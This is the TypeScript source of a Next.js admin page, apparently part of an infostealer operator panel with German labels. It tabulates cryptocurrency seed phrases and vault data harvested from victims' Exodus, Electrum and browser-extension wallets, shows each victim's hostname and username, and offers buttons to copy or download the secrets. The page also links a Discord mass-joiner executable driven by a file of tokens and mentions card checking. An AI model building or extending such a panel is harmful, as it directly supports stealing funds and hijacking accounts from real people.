import Link from "next/link";
import { Download, Terminal, Wallet } from "lucide-react";
import { requireAdmin } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { operatorId } from "@/lib/operator";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Card } from "@/components/ui/card";
import { EmptyState } from "@/components/ui/empty-state";
import { CopyText } from "@/components/shared/copy-text";
import { MiscTools } from "@/components/admin/misc-tools";
import { timeAgo } from "@/lib/utils";

export const metadata = { title: "Sonstiges" };
export const dynamic = "force-dynamic";

/** Operator toolbox: wallet vaults, card validation, joiner download. */
export default async function MiscPage() {
  await requireAdmin();
  const ownerId = await operatorId();

  const wallets = await db.logEntry.findMany({
    where: { ownerId, category: "wallets" },
    orderBy: { createdAt: "desc" },
    take: 50,
    include: { session: { select: { id: true, hostname: true, user: true } } },
  });

  return (
    <div className="mx-auto max-w-[1100px]">
      <div className="mb-4">
        <div className="mb-1 font-mono text-[9.5px] uppercase tracking-[0.16em] text-faint">
          Operator
        </div>
        <h1 className="text-[26px] font-semibold tracking-[-0.03em] sm:text-[30px]">Sonstiges</h1>
        <p className="mt-1 text-[11.5px] text-muted">
          Karten prüfen, Wallet-Material durchgehen, Adresse hinterlegen.
        </p>
      </div>

      <MiscTools />

      <Card className="mt-3 flex flex-wrap items-center justify-between gap-3 p-4">
        <div>
          <div className="flex items-center gap-2 text-[12px] font-semibold">
            <Terminal className="size-3.5 text-emerald" /> Discord Massen-Joiner (EXE)
          </div>
          <p className="mt-1 max-w-xl text-[10.5px] leading-5 text-muted">
            Standalone-Tool für Windows: Token-Datei reinziehen, Invite eintragen, Enter. Parallele
            Verbindungen, automatisches Backoff bei Rate-Limits. Reports pro Lauf: joined.txt,
            failed.txt, retry.txt (Captcha/Ratelimit), limit.txt (100 Server voll), report.csv.
          </p>
        </div>
        <Button asChild size="sm" variant="secondary" className="h-8">
          <a href="/emerald-joiner.exe" download>
            <Download className="size-3.5" /> joiner.exe
          </a>
        </Button>
      </Card>

      <Card className="mt-3 overflow-hidden">
        <div className="flex items-center justify-between border-b border-border px-4 py-2.5">
          <h2 className="flex items-center gap-2 text-[11.5px] font-semibold">
            <Wallet className="size-3.5 text-amber-300" /> Wallets
          </h2>
          <Badge variant="outline">{wallets.length}</Badge>
        </div>
        {wallets.length === 0 ? (
          <EmptyState
            icon={Wallet}
            title="Keine Wallets erfasst"
            description="Sobald ein Client Exodus, Electrum oder eine Wallet-Extension hat, landet das Material hier."
          />
        ) : (
          <div className="overflow-x-auto">
            <table className="table-dense w-full min-w-[760px]">
              <thead>
                <tr>
                  <th>Wallet</th>
                  <th>Material</th>
                  <th>Client</th>
                  <th>Zeit</th>
                  <th className="text-right">Aktion</th>
                </tr>
              </thead>
              <tbody>
                {wallets.map((row) => {
                  const d = row.data as Record<string, string>;
                  const secret = d.seed ?? d.vault ?? d.payload ?? d.value ?? "";
                  return (
                    <tr key={row.id}>
                      <td className="text-[11px] font-medium">{d.wallet ?? "Wallet"}</td>
                      <td className="max-w-[320px] truncate font-mono text-[10px] text-emerald/80">
                        {d.cipher ? `[${d.cipher}] ` : ""}
                        {secret}
                      </td>
                      <td className="text-[10px] text-muted">
                        <Link href={`/clients/${row.session.id}`} className="hover:text-emerald">
                          {row.session.hostname}
                        </Link>
                        <div className="text-[9px] text-faint">{row.session.user}</div>
                      </td>
                      <td className="whitespace-nowrap text-[9.5px] text-faint">{timeAgo(row.createdAt)}</td>
                      <td>
                        <div className="flex justify-end gap-1">
                          <CopyText value={secret} label="Secret kopieren" />
                          <Button asChild variant="ghost" size="icon-sm" title="Zeile laden">
                            <a href={`/api/logs/${row.id}/download`}>
                              <Download />
                            </a>
                          </Button>
                        </div>
                      </td>
                    </tr>
                  );
                })}
              </tbody>
            </table>
          </div>
        )}
      </Card>
    </div>
  );
}
